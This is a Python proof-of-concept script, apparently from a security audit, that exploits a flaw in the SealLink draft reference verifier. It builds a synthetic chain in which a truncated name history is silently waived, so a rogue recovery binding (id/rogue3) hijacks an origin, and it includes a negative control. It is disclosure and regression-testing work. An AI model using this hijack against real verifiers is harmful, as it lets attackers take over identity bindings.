#!/usr/bin/env python3
"""PoC C1-04 (F-04, BLOCKER, Class I): Truncated B_2 History Silently Waived
Inside pending_rec While awaiting_activation == True -> Rogue 0x0c Origin Hijack.

Proves against unmodified SealLink v1.0.0-draft.24 (58ab5b5af4d1a8c1):
  1. Positive Exploit:
     Autonomous origin O binds initially to B_1 (id/alice1) with dual_party_delayed
     emergency recovery (delay_blocks=144). At h=20, B_1 initiates a lawful 0x13
     voluntary rebind to B_2 (id/alice2), maturing at h=164 (awaiting_activation=True).
     At h=170 (before Step-3 activation is visible), a rogue 0x0c recovery spends
     the recovery_seal targeting rogue B_3 (id/rogue3), opening pending_rec with
     deadline=314.
     B_2's history is TRUNCATED at h=180 (history_truncated=True,
     first_error_height=180), hiding B_2's honest Step-3 activation (h=190) and
     honest 0x10 cancellation (h=200)!
     Because seallink_verifier.py:7636 nests _binding_history_ok_until(nrec_pr,
     win_end) inside `if not awaiting_activation:`, the verifier SILENTLY WAIVES
     B_2's truncation and PROMOTES ROGUE B_3 as O's active autonomous binding
     (verdict == ADMIT / effective_binding.name == "id/rogue3")!
  2. Negative Control:
     When B_2 completes Step-3 activation at h=166 (making awaiting_activation=False)
     and experiences the exact same truncation at h=180 after the same rogue 0x0c
     at h=170, line 7636 runs and cleanly fails closed with ORIGIN_STATUS_INCOMPLETE.
"""
import copy
import hashlib
import os
import sys

REPO_ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), "..", ".."))
sys.path.insert(0, os.path.join(REPO_ROOT, "tools"))

import seallink_ref as sl
import seallink_verifier as sv

NET = "main"
GEN = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
BASE_TIME = 1_760_000_000


def _h(label: str) -> str:
    return hashlib.sha256(label.encode()).hexdigest()


def _der_sig() -> str:
    return "30440220" + ("11" * 32) + "0220" + ("22" * 32) + "01"


def _name_firstupdate_script(name: str, val_str: str, owner_pol: dict) -> str:
    spk, _ = sl.compile_script_policy(owner_pol)
    return (
        bytes([0x52])
        + sl._push_data(name.encode("utf-8"))
        + sl._push_data(b"\x22" * 20)
        + sl._push_data(val_str.encode("utf-8"))
        + bytes([0x6D, 0x6D])
        + spk
    ).hex()


def _name_update_script(name: str, val_str: str, owner_pol: dict) -> str:
    spk, _ = sl.compile_script_policy(owner_pol)
    return (
        bytes([0x53])
        + sl._push_data(name.encode("utf-8"))
        + sl._push_data(val_str.encode("utf-8"))
        + bytes([0x6D, 0x75])
        + spk
    ).hex()


def _mk_key(label: str) -> dict:
    sk = sl.deterministic_privkey(label)
    cpk = sl.compressed_pubkey(sk)
    xpk = sl.xonly_pubkey(sk)
    pol = {"kind": "key", "pk": cpk}
    spk = sl.compile_script_policy(pol)[0].hex()
    return {"cpk": cpk, "pol": pol, "sk": sk, "spk": spk, "xpk": xpk}


def _ensure_fund(cd: dict, label: str, cpk: str) -> str:
    ftx = _h(f"fund-{label}")
    if ftx not in cd["txs"]:
        spk = sl.compile_script_policy({"kind": "key", "pk": cpk})[0].hex()
        cd["txs"][ftx] = {
            "block_hash": _h("blk-1"),
            "block_time": cd["block_times"]["1"],
            "confirmed_height": 1,
            "inputs": [],
            "outputs": {"0": {"script_pubkey_hex": spk, "value_sat": 100000}},
        }
    return ftx


def main() -> int:
    assert sv.jsonschema_available(), "jsonschema Draft 2020-12 MUST be installed"

    tip_h = 350
    blocks = {_h(f"blk-{h}"): h for h in range(1, tip_h + 1)}
    block_times = {str(h): BASE_TIME + h * 600 for h in range(1, tip_h + 1)}
    tip_hash = _h(f"blk-{tip_h}")
    tip_time = block_times[str(tip_h)]

    cd: dict = {
        "best_header_height": tip_h,
        "block_times": block_times,
        "blocks": blocks,
        "clock_watermark": tip_time,
        "comparison_peers": [{"hash_at_tip": tip_hash, "healthy": True, "height": tip_h, "id": "p1"}],
        "genesis": GEN,
        "in_ibd": False,
        "names": {},
        "network": NET,
        "node_reachable": True,
        "now": tip_time,
        "observation_bracket": {
            "consistent": True,
            "end": {"hash": tip_hash, "height": tip_h},
            "start": {"hash": tip_hash, "height": tip_h},
        },
        "tip_first_sight": tip_time,
        "tip_hash": tip_hash,
        "tip_header_time": tip_time,
        "tip_height": tip_h,
        "txindex": True,
        "txs": {},
    }

    # Keys
    k_iss_own = _mk_key("c1-04-iss-own")
    k_iss_cred = _mk_key("c1-04-iss-cred")
    k_subj_init = _mk_key("c1-04-subj-init")
    k_b1 = _mk_key("c1-04-b1-owner")
    k_b2 = _mk_key("c1-04-b2-owner")
    k_b3 = _mk_key("c1-04-rogue-b3-owner")
    k_disp = _mk_key("c1-04-disposer")
    k_arb = _mk_key("c1-04-arbiter")
    k_bseal = _mk_key("c1-04-bseal")
    k_sseal = _mk_key("c1-04-sseal")

    # Trusted origin issuer id/registry at h=2
    iss_reg_tx = _h("reg-id/registry")
    iss_val = sl.jcs_encode({"link": {"cred": k_iss_cred["xpk"]}}).decode()
    iss_spk_fu = _name_firstupdate_script("id/registry", iss_val, k_iss_own["pol"])
    cd["txs"][iss_reg_tx] = {
        "block_hash": _h("blk-2"),
        "block_time": block_times["2"],
        "confirmed_height": 2,
        "inputs": [{"prev_txid": _ensure_fund(cd, "iss", k_iss_own["cpk"]), "prev_vout": 0, "witness": [_der_sig(), k_iss_own["cpk"]]}],
        "outputs": {"0": {"script_pubkey_hex": iss_spk_fu, "value_sat": 10000}},
    }
    cd["names"]["id/registry"] = {
        "history_available": True,
        "history_truncated": False,
        "last_update_height": 2,
        "owner_policy": k_iss_own["pol"],
        "registration": {"txid": iss_reg_tx, "vout": 0},
        "updates": [
            {
                "block_hash": _h("blk-2"),
                "confirmed_height": 2,
                "firstupdate_self_funded": True,
                "op": "NAME_FIRSTUPDATE",
                "output_script_hex": iss_spk_fu,
                "owner_authored": True,
                "owner_policy": k_iss_own["pol"],
                "prev_owner_sighash_all": True,
                "txid": iss_reg_tx,
                "value": iss_val,
                "vout": 0,
            }
        ],
        "value": iss_val,
    }
    iss_pin = {
        "name": "id/registry",
        "owner_policy": k_iss_own["pol"],
        "registration": {"txid": iss_reg_tx, "vout": 0},
        "role_policy": {"m": 1, "pks": [k_iss_cred["xpk"]]},
    }

    # Seals for origin: binding_seal (h=3), status_seal (h=3), recovery_seal (both_of_2(disp, arb), h=3)
    rec_pol = {"keys": sl.canonical_branch_pair(k_disp["cpk"], k_arb["cpk"]), "kind": "branch", "template": "both_of_2"}
    rec_spk_b, rec_ws_b = sl.compile_script_policy(rec_pol)
    rec_spk = rec_spk_b.hex()
    assert rec_ws_b is not None

    bseal_tx = _h("tx-bseal")
    sseal_tx = _h("tx-sseal")
    rseal0_tx = _h("tx-rseal-0")
    bind_tx = _h("tx-bind-b1")
    rec_tx = _h("tx-0x0c-rogue-b3")

    cd["txs"][bseal_tx] = {
        "block_hash": _h("blk-3"),
        "block_time": block_times["3"],
        "confirmed_height": 3,
        "inputs": [{"prev_txid": _ensure_fund(cd, "bseal", k_bseal["cpk"]), "prev_vout": 0, "witness": [_der_sig(), k_bseal["cpk"]]}],
        "outputs": {"0": {"script_pubkey_hex": k_bseal["spk"], "spent_by_txid": bind_tx, "value_sat": 5000}},
    }
    cd["txs"][sseal_tx] = {
        "block_hash": _h("blk-3"),
        "block_time": block_times["3"],
        "confirmed_height": 3,
        "inputs": [{"prev_txid": _ensure_fund(cd, "sseal", k_sseal["cpk"]), "prev_vout": 0, "witness": [_der_sig(), k_sseal["cpk"]]}],
        "outputs": {"0": {"script_pubkey_hex": k_sseal["spk"], "value_sat": 5000}},
    }
    cd["txs"][rseal0_tx] = {
        "block_hash": _h("blk-3"),
        "block_time": block_times["3"],
        "confirmed_height": 3,
        "inputs": [{"prev_txid": _ensure_fund(cd, "rseal0", k_disp["cpk"]), "prev_vout": 0, "witness": [_der_sig(), k_disp["cpk"]]}],
        "outputs": {"0": {"script_pubkey_hex": rec_spk, "spent_by_txid": rec_tx, "value_sat": 5000}},
    }

    # Origin cert (autonomous person, dual_party_delayed recovery delay=144) anchored at h=5
    origin_p = {
        "binding_seal": {"script_policy": k_bseal["pol"], "txid": bseal_tx, "vout": 0},
        "claims": {"intended_name": "id/alice1", "intended_owner_policy": k_b1["pol"]},
        "genesis": GEN,
        "issuer": iss_pin,
        "name_recovery": {
            "arbiter_pk": k_arb["cpk"],
            "delay_blocks": 144,
            "disposer_pk": k_disp["cpk"],
            "mode": "dual_party_delayed",
            "recovery_seal": {"script_policy": rec_pol, "txid": rseal0_tx, "vout": 0},
        },
        "network": NET,
        "origin_class": "person",
        "request_sha256": _h("origin-req"),
        "status_seal": {"script_policy": k_sseal["pol"], "txid": sseal_tx, "vout": 0},
        "subject_initial_key": k_subj_init["xpk"],
        "type": "seallink-origin/1",
    }
    origin_env = sl.sign_envelope(origin_p, [k_iss_cred["sk"]])
    origin_id = sl.object_id(origin_p)

    origin_tx = _h("tx-0x09-origin")
    cd["txs"][origin_tx] = {
        "block_hash": _h("blk-5"),
        "block_time": block_times["5"],
        "confirmed_height": 5,
        "inputs": [{"prev_txid": _ensure_fund(cd, "orgtx", k_iss_own["cpk"]), "prev_vout": 0, "witness": [_der_sig(), k_iss_own["cpk"]]}],
        "outputs": {"0": {"script_pubkey_hex": sl.encode_opreturn(0x09, sl.content_addr(origin_env)).hex(), "value_sat": 0}},
    }

    # B_1 (id/alice1) registered at h=6 with link.origin == origin_id; bound at h=7 via 0x0c
    b1_reg_tx = _h("reg-id/alice1")
    b1_val = sl.jcs_encode({"link": {"origin": origin_id}}).decode()
    b1_fu_spk = _name_firstupdate_script("id/alice1", b1_val, k_b1["pol"])
    cd["txs"][b1_reg_tx] = {
        "block_hash": _h("blk-6"),
        "block_time": block_times["6"],
        "confirmed_height": 6,
        "inputs": [{"prev_txid": _ensure_fund(cd, "b1", k_b1["cpk"]), "prev_vout": 0, "witness": [_der_sig(), k_b1["cpk"]]}],
        "outputs": {"0": {"script_pubkey_hex": b1_fu_spk, "value_sat": 10000}},
    }
    b1_obj = {
        "binding_mode": "initial",
        "genesis": GEN,
        "name": "id/alice1",
        "network": NET,
        "origin_id": origin_id,
        "owner_policy": k_b1["pol"],
        "registration": {"txid": b1_reg_tx, "vout": 0},
        "seq": 1,
        "type": "seallink-name-binding/1",
    }
    b1_id = sl.object_id(b1_obj)
    cd["txs"][bind_tx] = {
        "block_hash": _h("blk-7"),
        "block_time": block_times["7"],
        "confirmed_height": 7,
        "inputs": [{"prev_txid": bseal_tx, "prev_vout": 0, "witness": [_der_sig(), k_bseal["cpk"]]}],
        "outputs": {
            "0": {
                "script_pubkey_hex": sl.encode_opreturn(0x0C, b1_id, reg_txid_hex=b1_reg_tx, reg_vout=0).hex(),
                "value_sat": 0,
            }
        },
    }

    # B_2 (id/alice2) self-funded FIRSTUPDATE (T_offer) at h=18 with consent output at vout=1 locked to B_2.owner_policy
    b2_reg_tx = _h("reg-id/alice2")
    b2_val_init = "{}"
    b2_fu_spk = _name_firstupdate_script("id/alice2", b2_val_init, k_b2["pol"])
    tx_13 = _h("tx-0x13-rebind-b2")
    cd["txs"][b2_reg_tx] = {
        "block_hash": _h("blk-18"),
        "block_time": block_times["18"],
        "confirmed_height": 18,
        "inputs": [{"prev_txid": _ensure_fund(cd, "b2", k_b2["cpk"]), "prev_vout": 0, "witness": [_der_sig(), k_b2["cpk"]]}],
        "outputs": {
            "0": {"script_pubkey_hex": b2_fu_spk, "value_sat": 10000},
            "1": {"script_pubkey_hex": k_b2["spk"], "spent_by_txid": tx_13, "value_sat": 2000},
        },
    }
    b2_obj = {
        "binding_mode": "voluntary",
        "consent_outpoint": {"txid": b2_reg_tx, "vout": 1},
        "delay_blocks": 144,
        "genesis": GEN,
        "name": "id/alice2",
        "network": NET,
        "origin_id": origin_id,
        "owner_policy": k_b2["pol"],
        "registration": {"txid": b2_reg_tx, "vout": 0},
        "seq": 2,
        "supersedes_binding_id": b1_id,
        "type": "seallink-name-binding/1",
    }
    b2_id = sl.object_id(b2_obj)

    # B_1 emits 0x13 voluntary rebind at h=20 (clears value to "{}" per SPEC-04 §6.1; matures at h=20+144=164 -> awaiting_activation=True on B_2!)
    b1_upd13_spk = _name_update_script("id/alice1", "{}", k_b1["pol"])
    cd["txs"][tx_13] = {
        "block_hash": _h("blk-20"),
        "block_time": block_times["20"],
        "confirmed_height": 20,
        "inputs": [
            {"prev_txid": b1_reg_tx, "prev_vout": 0, "witness": [_der_sig(), k_b1["cpk"]]},
            {"prev_txid": b2_reg_tx, "prev_vout": 1, "witness": [_der_sig(), k_b2["cpk"]]},
        ],
        "outputs": {
            "0": {"script_pubkey_hex": b1_upd13_spk, "value_sat": 10000},
            "1": {
                "script_pubkey_hex": sl.encode_opreturn(
                    0x13, b2_id, b2_reg_txid_hex=b2_reg_tx, b2_reg_vout=0, delay_blocks=144
                ).hex(),
                "value_sat": 0,
            },
        },
    }
    cd["names"]["id/alice1"] = {
        "history_available": True,
        "history_truncated": False,
        "last_update_height": 20,
        "owner_policy": k_b1["pol"],
        "registration": {"txid": b1_reg_tx, "vout": 0},
        "updates": [
            {
                "block_hash": _h("blk-6"),
                "confirmed_height": 6,
                "firstupdate_self_funded": True,
                "op": "NAME_FIRSTUPDATE",
                "output_script_hex": b1_fu_spk,
                "owner_authored": True,
                "owner_policy": k_b1["pol"],
                "prev_owner_sighash_all": True,
                "txid": b1_reg_tx,
                "value": b1_val,
                "vout": 0,
            },
            {
                "block_hash": _h("blk-20"),
                "confirmed_height": 20,
                "op": "NAME_UPDATE",
                "opreturns": [
                    {
                        "script_pubkey_hex": sl.encode_opreturn(
                            0x13, b2_id, b2_reg_txid_hex=b2_reg_tx, b2_reg_vout=0, delay_blocks=144
                        ).hex(),
                        "value_sat": 0,
                    }
                ],
                "output_script_hex": b1_upd13_spk,
                "owner_authored": True,
                "owner_policy": k_b1["pol"],
                "prev_input": {
                    "sighash_bytes": [0x01],
                    "txid": b1_reg_tx,
                    "vout": 0,
                    "witness_policy": k_b1["pol"],
                },
                "prev_owner_sighash_all": True,
                "txid": tx_13,
                "value": "{}",
                "vout": 0,
            },
        ],
        "value": "{}",
    }

    # Rogue B_3 (id/rogue3) registered at h=168 with link.origin == origin_id
    b3_reg_tx = _h("reg-id/rogue3")
    b3_val = sl.jcs_encode({"link": {"origin": origin_id}}).decode()
    b3_fu_spk = _name_firstupdate_script("id/rogue3", b3_val, k_b3["pol"])
    cd["txs"][b3_reg_tx] = {
        "block_hash": _h("blk-168"),
        "block_time": block_times["168"],
        "confirmed_height": 168,
        "inputs": [{"prev_txid": _ensure_fund(cd, "b3", k_b3["cpk"]), "prev_vout": 0, "witness": [_der_sig(), k_b3["cpk"]]}],
        "outputs": {"0": {"script_pubkey_hex": b3_fu_spk, "value_sat": 10000}},
    }
    cd["names"]["id/rogue3"] = {
        "history_available": True,
        "history_truncated": False,
        "last_update_height": 168,
        "owner_policy": k_b3["pol"],
        "registration": {"txid": b3_reg_tx, "vout": 0},
        "updates": [
            {
                "block_hash": _h("blk-168"),
                "confirmed_height": 168,
                "firstupdate_self_funded": True,
                "op": "NAME_FIRSTUPDATE",
                "output_script_hex": b3_fu_spk,
                "owner_authored": True,
                "owner_policy": k_b3["pol"],
                "prev_owner_sighash_all": True,
                "txid": b3_reg_tx,
                "value": b3_val,
                "vout": 0,
            }
        ],
        "value": b3_val,
    }

    # Rogue 0x0c recovery tx at h=170 spending recovery_seal -> proposes B_3 (deadline = 170+144 = 314)
    b3_obj = {
        "binding_mode": "recovery",
        "genesis": GEN,
        "name": "id/rogue3",
        "network": NET,
        "next_recovery_policy": rec_pol,
        "next_recovery_vout": 1,
        "origin_id": origin_id,
        "owner_policy": k_b3["pol"],
        "registration": {"txid": b3_reg_tx, "vout": 0},
        "seq": 3,
        "supersedes_binding_id": b2_id,
        "type": "seallink-name-binding/1",
    }
    b3_id = sl.object_id(b3_obj)
    cd["txs"][rec_tx] = {
        "block_hash": _h("blk-170"),
        "block_time": block_times["170"],
        "confirmed_height": 170,
        "inputs": [{"prev_txid": rseal0_tx, "prev_vout": 0, "witness": ["", _der_sig(), _der_sig(), rec_ws_b.hex()]}],
        "outputs": {
            "0": {
                "script_pubkey_hex": sl.encode_opreturn(0x0C, b3_id, reg_txid_hex=b3_reg_tx, reg_vout=0).hex(),
                "value_sat": 0,
            },
            "1": {"script_pubkey_hex": rec_spk, "value_sat": 5000},
        },
    }

    # --- POSITIVE EXPLOIT: B_2 is TRUNCATED at h=180 while awaiting_activation == True ---
    # (hides B_2's honest Step-3 activation at h=190 AND honest 0x10 cancellation at h=200!)
    cd_exploit = copy.deepcopy(cd)
    cd_exploit["names"]["id/alice2"] = {
        "first_error_height": 180,
        "history_available": True,
        "history_truncated": True,
        "last_update_height": 18,
        "owner_policy": k_b2["pol"],
        "registration": {"txid": b2_reg_tx, "vout": 0},
        "updates": [
            {
                "block_hash": _h("blk-18"),
                "confirmed_height": 18,
                "firstupdate_self_funded": True,
                "op": "NAME_FIRSTUPDATE",
                "output_script_hex": b2_fu_spk,
                "owner_authored": True,
                "owner_policy": k_b2["pol"],
                "prev_owner_sighash_all": True,
                "txid": b2_reg_tx,
                "value": b2_val_init,
                "vout": 0,
            }
        ],
        "value": b2_val_init,
    }

    origin_bundle = {
        "name_binding": b1_obj,
        "name_binding_txid": bind_tx,
        "origin": origin_env,
        "origin_anchor_txid": origin_tx,
        "rebind_bindings": [b2_obj],
        "recovery_bindings": [b3_obj],
    }

    trusted_iss_pin = {
        "name": iss_pin["name"],
        "registration": iss_pin["registration"],
    }
    v = sv.Tier1Verifier(
        NET,
        GEN,
        enforce_schemas=True,
        require_jsonschema=True,
        trusted_origin_issuer_pins=[trusted_iss_pin],
    )
    st_exp, err_exp = v.verify_origin_and_status(origin_bundle, sv.ChainView(cd_exploit))
    assert err_exp is None and st_exp is not None, f"Exploit expected hijacked ADMIT, got err={err_exp}"
    assert st_exp["effective_binding"]["name"] == "id/rogue3", f"Expected id/rogue3, got {st_exp['effective_binding']}"
    assert st_exp["capacity"] == "autonomous"

    # --- NEGATIVE CONTROL: Same truncation at h=180 when B_2 completed Step-3 activation at h=166 ---
    cd_nc = copy.deepcopy(cd_exploit)
    b2_act_tx = _h("tx-b2-step3-act-166")
    b2_act_val = sl.jcs_encode({"link": {"origin": origin_id}}).decode()
    b2_act_spk = _name_update_script("id/alice2", b2_act_val, k_b2["pol"])
    cd_nc["txs"][b2_act_tx] = {
        "block_hash": _h("blk-166"),
        "block_time": block_times["166"],
        "confirmed_height": 166,
        "inputs": [{"prev_txid": b2_reg_tx, "prev_vout": 0, "witness": [_der_sig(), k_b2["cpk"]]}],
        "outputs": {"0": {"script_pubkey_hex": b2_act_spk, "value_sat": 10000}},
    }
    cd_nc["names"]["id/alice2"]["last_update_height"] = 166
    cd_nc["names"]["id/alice2"]["value"] = b2_act_val
    cd_nc["names"]["id/alice2"]["updates"].append(
        {
            "block_hash": _h("blk-166"),
            "confirmed_height": 166,
            "op": "NAME_UPDATE",
            "output_script_hex": b2_act_spk,
            "owner_authored": True,
            "owner_policy": k_b2["pol"],
            "prev_input": {
                "sighash_bytes": [0x01],
                "txid": b2_reg_tx,
                "vout": 0,
                "witness_policy": k_b2["pol"],
            },
            "prev_owner_sighash_all": True,
            "txid": b2_act_tx,
            "value": b2_act_val,
            "vout": 0,
        }
    )
    st_nc, err_nc = v.verify_origin_and_status(origin_bundle, sv.ChainView(cd_nc))
    assert st_nc is None and err_nc == "ORIGIN_STATUS_INCOMPLETE", f"Negative control expected ORIGIN_STATUS_INCOMPLETE, got {st_nc}, {err_nc}"

    print("[PASS] poc_c1_04_b2_truncated_hijack:")
    print(f"  Exploit (B_2 truncated at h=180 while awaiting_activation=True):  PROMOTED rogue binding {st_exp['effective_binding']['name']} (capacity={st_exp['capacity']})")
    print(f"  Negative Control (same truncation with awaiting_activation=False): REFUSE {err_nc}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
